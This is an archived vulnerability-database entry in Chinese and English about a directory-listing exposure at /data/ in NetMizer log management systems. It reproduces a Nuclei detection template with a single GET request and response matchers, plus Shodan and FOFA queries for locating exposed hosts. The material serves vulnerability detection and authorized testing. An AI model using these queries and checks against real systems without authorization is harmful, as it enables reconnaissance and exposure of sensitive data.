---
title: 'netmizer-data-listing: NetMizer LogManagement System Data - Directory Exposure'
cve: ''
severity: 高危
type: ''
vendor: ''
product: NetMizer LogManagement System Data
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/netmizer/netmizer-data-listing.yaml
biupoc_url: https://poc.biu.life/ti/6ZvYtrhUP5wNeNblPnJybQuqW_WIP2A3qxX6lio4tr16GMSnQ3wDBBovC6byREqzDwecU2wgdndOSLTat0TQVdEFvxQKc2ZHqnTGmhZPxLXuYnrzJtTZXF92kTInG9qU-8Y
references:
- https://github.com/SleepingBag945/dddd/blob/main/Update.md
- https://github.com/projectdiscovery/nuclei-templates
- https://raw.githubusercontent.com/projectdiscovery/nuclei-templates/main/http/vulnerabilities/netmizer/netmizer-data-listing.yaml
- https://update.nsfocusglobal.com/update/listNewipsDetail/v/rule5.6.11_v2
- https://github.com/0day404/vulnerability-poc
- https://cwe.mitre.org/data/definitions/548.html
---

# netmizer-data-listing: NetMizer LogManagement System Data - Directory Exposure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/6ZvYtrhUP5wNeNblPnJybQuqW_WIP2A3qxX6lio4tr16GMSnQ3wDBBovC6byREqzDwecU2wgdndOSLTat0TQVdEFvxQKc2ZHqnTGmhZPxLXuYnrzJtTZXF92kTInG9qU-8Y) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：NetMizer LogManagement System Data
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Directory Exposure vulnerability in the NetMizer log management system of Beijing Lingzhou Network Technology Co., Ltd. Due to the loose control of /data, attackers can use this vulnerability to obtain sensitive information.

## PoC

```yaml
id: netmizer-data-listing

info:
  name: NetMizer LogManagement System Data - Directory Exposure
  author: DhiyaneshDk
  severity: high
  description: |
    Directory Exposure vulnerability in the NetMizer log management system of Beijing Lingzhou Network Technology Co., Ltd. Due to the loose control of /data, attackers can use this vulnerability to obtain sensitive information.
  reference:
    - https://github.com/Threekiii/Awesome-POC/blob/master/%E7%BD%91%E7%BB%9C%E8%AE%BE%E5%A4%87%E6%BC%8F%E6%B4%9E/NetMizer%20%E6%97%A5%E5%BF%97%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F%20data%20%E7%9B%AE%E5%BD%95%E9%81%8D%E5%8E%86%E6%BC%8F%E6%B4%9E.md
  metadata:
    verified: true
    max-request: 1
    shodan-query: title:"NetMizer"
    fofa-query: title="NetMizer 日志管理系统"
  tags: netmizer,exposure,listing,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/data/"

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - 'Index of /data'
          - 'bin/'
        condition: and

      - type: word
        part: header
        words:
          - 'text/html'

      - type: status
        status:
          - 200
# digest: 490a00463044022061c6cfe29d27e88b806a59bf5a7c5c45fa542467fd4bd248e3476edf2b64092402207b908c3651c16c5c63ac32503a2e100ed32f580c020c1e63aa32a758b1a82422:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_netmizer-data-listing-netmizer-logmanagement-system-data-directory-exposure.yaml`](../../pocs/2025/2025_netmizer-data-listing-netmizer-logmanagement-system-data-directory-exposure.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/netmizer/netmizer-data-listing.yaml
- https://github.com/SleepingBag945/dddd/blob/main/Update.md
- https://github.com/projectdiscovery/nuclei-templates
- https://raw.githubusercontent.com/projectdiscovery/nuclei-templates/main/http/vulnerabilities/netmizer/netmizer-data-listing.yaml
- https://update.nsfocusglobal.com/update/listNewipsDetail/v/rule5.6.11_v2
- https://github.com/0day404/vulnerability-poc
- https://cwe.mitre.org/data/definitions/548.html
